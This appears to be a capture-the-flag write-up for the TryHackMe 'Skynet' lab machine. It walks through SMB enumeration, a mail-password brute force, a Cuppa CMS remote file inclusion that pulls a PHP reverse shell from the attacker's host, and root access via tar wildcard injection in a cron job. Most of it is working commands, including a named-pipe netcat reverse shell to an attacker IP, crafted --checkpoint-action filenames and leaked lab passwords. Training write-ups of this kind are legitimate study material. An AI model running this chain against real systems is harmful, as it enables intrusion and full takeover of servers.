+++
title = "SkyNet - Web-pentesting - tryhackme"
date = "2026-12-08"
author = "Silent Resistor"
+++

## 1. Recon and geting foodhold.
- Nmap scan: It revealed http, smb (samba smbd) server up.
```bash
sudo nmap -sC -A --reason  10.48.136.129
# PORT    STATE SERVICE     REASON         VERSION
# 22/tcp  open  ssh         syn-ack ttl 64 OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
# |_http-title: Skynet
# |_http-server-header: Apache/2.4.18 (Ubuntu)
# 110/tcp open  pop3        syn-ack ttl 64 Dovecot pop3d
# |_pop3-capabilities: TOP AUTH-RESP-CODE PIPELINING SASL CAPA UIDL RESP-CODES
# 139/tcp open  netbios-ssn syn-ack ttl 64 Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
# 143/tcp open  imap        syn-ack ttl 64 Dovecot imapd
# |_imap-capabilities: more LOGIN-REFERRALS SASL-IR Pre-login IMAP4rev1 IDLE have capabilities ENABLE LITERAL+ post-login LOGINDISABLEDA0001 listed OK ID
# 445/tcp open  netbios-ssn syn-ack ttl 64 Samba smbd 4.3.11-Ubuntu (workgroup: WORKGROUP)
```

- Add the DNS to /etc/hosts: `echo "10.48.134.82 skynet.thm" | sudo tee /etc/hosts`

- Recon on the smb server.
```bash
# Either we can use the smb client or the nxc, 

# using the smbclient, do not enter the password over prompt.
# -L list the shares, -U username 
smbclient -L '\\skynet.thm' -U 'guest'
# Alternatively we can we use the nxc
# 139 --> Access SMB server through NetBios (135) serice (old design)
# 445 --> Access Directly SMB server.
nxc smb skynet.thm --port 139 -u 'guest' -p '' --shares

# upon checking shares, anonymous share seems to be readable
# Also, we can see Miles username: milesdyson
# access this share and download the files
smbclient '\\skynet.thm\anonymous' -U 'guest'
smb> get attention.txt
smb> get logs/log1.txt
# reading attention.txt, logs/log1.txt` provides password candidtes for the mail server for Miles.
```

- Directory Enumeration
```bash
# Using the dirsearch to enumerate the directories
dirsearch -u http://skynet.thm -t 50 
# [23:00:45] 301 -  315B  - /squirrelmail  ->  http://skynet.thm/squirrelmail/

# squirrelmail is mail client, and we already have the username `milesdyson` and password candidates from `log1.txt`. 
# We have brute forced the password to access Miles's inbox. Using the Burp 
# It reveals, the Creds as, `milesdyson:cyborg007haloterminator`

# get inside the mail client, and upon first email, smb password for the milesdyson is revelead.
# "We have changed your smb password after system malfunction. Password: )s{A&2Z=F^n_E.B`"
```

- Get back to SMB with Miles creds
```bash
# using miles creds revealed through the Mail client
# Listing the shares
smbclient -L '//skynet.thm' -U 'milesdyson' #Password: )s{A&2Z=F^n_E.B`

# Now accessing the share 'milesdyson'
smbclient '//skynet.thm/milesdyson' -U milesdyson  #Password: )s{A&2Z=F^n_E.B`
# Upon searching found a file, which reveals a open web directory
smb> get notes/important.txt

cat notes/important.txt
# 1. Add features to beta CMS /45kra24zxs28v3yd
# 2. Work on T-800 Model 101 blueprints
# 3. Spend more time with my wife

# look whats there in this web directory.
curl -fssL http://skynet.thm/45kra24zxs28v3yd/

# Lets enumerate this subdirectory again
dirsearch -u http://skynet.thm/45kra24zxs28v3yd -t 50
# [23:13:38] 301 -  333B  - /45kra24zxs28v3yd/administrator  ->  http://skynet.thm/45kra24zxs28v3yd/administrator/

# this revealed the administration directory /administrator/
# having a lookat the administration directory, Its is CUPPA - CMS Application.
# Haing a quick look at its vulnerabiities
searchsploit CUPPA CMS
#Cuppa CMS - '/alertConfigField.php' Local/Remote File  | php/webapps/25971.txt

# Upon looking at the exploit at: https://www.exploit-db.com/exploits/25971
# Reveals there is LFI/RFI vulnerability at the endpoint `http://skynet.thm/45kra24zxs28v3yd/administrator/alerts/alertConfigField.php?urlConfig=`.
# This is due to non-sanitisation of user input in CUPPA CMS Source code at:
# /alerts/alertConfigField.php:22     <?php include($_REQUEST["urlConfig"]); ?>
# Authors also, mentioned PHP code code here can be evaluated.

# So, without making a delay, downloaded the PHP shell code.
wget https://github.com/pentestmonkey/php-reverse-shell/raw/refs/heads/master/php-reverse-shell.php -O shell.php
# replaces the Attacker IP and POrt in the shell.php
# start the http server, and a listner for reversshell
python -m http.server &
nc -lvnp 4444

# now trigger the end point with the remote flile
curl http://skynet.thm/45kra24zxs28v3yd/administrator/alerts/alertConfigField.php?urlConfig=http://192.168.137.71:8000/shell.php
# This will get us the reverse shell on the listner.
```

## 2. Priv Escalation.
- Now, we have intial foothold on the target server.
```bash
# trying to stabilize the shell
python3 -c "import pty; pty.spawn('/bin/bash')"
export TERM=xterm
#Ctrl+Z
stty -raw echo; fg

stty --all
stty rows 24 columns 190


# Once we good with the shell, we can start enumerating the machine.
# Upon looking at the /etc/crontab, root user runs a file `/home/milesdyson/backups/backup.sh` for every minute.
# And backup.sh, which has usage of `tar` command with the wildcards, by using specifically crafted filenames, 
# we can inject arbitary arguments to shell, and run by other users (root).

# Lets say backup.sh has below line,
cd /var/www/html
tar cf /home/milesdyson/backups/backup.tgz * 

# and we created few arbitary filenames, just as above command will execute the arbitary scripts.
ls -la /var/www/html                                                                 
# -rw-rw-rw- 1 www-data www-data     0 Dec  9 16:24 --checkpoint-action=exec=sh shell.sh
# -rw-rw-rw- 1 www-data www-data     0 Dec  9 16:22 --checkpoint=1
# drwxr-xr-x 8 www-data www-data  4096 Dec  9 16:24 .
# drwxr-xr-x 3 root     root      4096 Sep 17  2019 ..
# drwxr-xr-x 3 www-data www-data  4096 Sep 17  2019 45kra24zxs28v3yd
# drwxr-xr-x 2 www-data www-data  4096 Sep 17  2019 admin
# drwxr-xr-x 3 www-data www-data  4096 Sep 17  2019 ai
# drwxr-xr-x 2 www-data www-data  4096 Sep 17  2019 config
# drwxr-xr-x 2 www-data www-data  4096 Sep 17  2019 css
# -rw-r--r-- 1 www-data www-data 25015 Sep 17  2019 image.png
# -rw-r--r-- 1 www-data www-data   523 Sep 17  2019 index.html
# drwxr-xr-x 2 www-data www-data  4096 Sep 17  2019 js
# -rwxrwxrwx 1 www-data www-data    99 Dec  9 16:37 shell.sh
# -rw-r--r-- 1 www-data www-data  2667 Sep 17  2019 style.css


# effectively the command becomes, there by executing the shell.sh
tar cf /home/milesdyson/backups/backup.tgz --checkpoint=1 --checkpoint-action=exec=sh shell.sh *

# so, without making delay. start the listener on the attacker machine, nc -lvnp 4443, and run below on target.
echo "rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | nc 192.168.137.71 4443 1>/tmp/bkpipe" > /var/www/html/shell.sh

# probably you will get the shell with the root. 
# get the flaga.
cat /root/root.txt
```






























































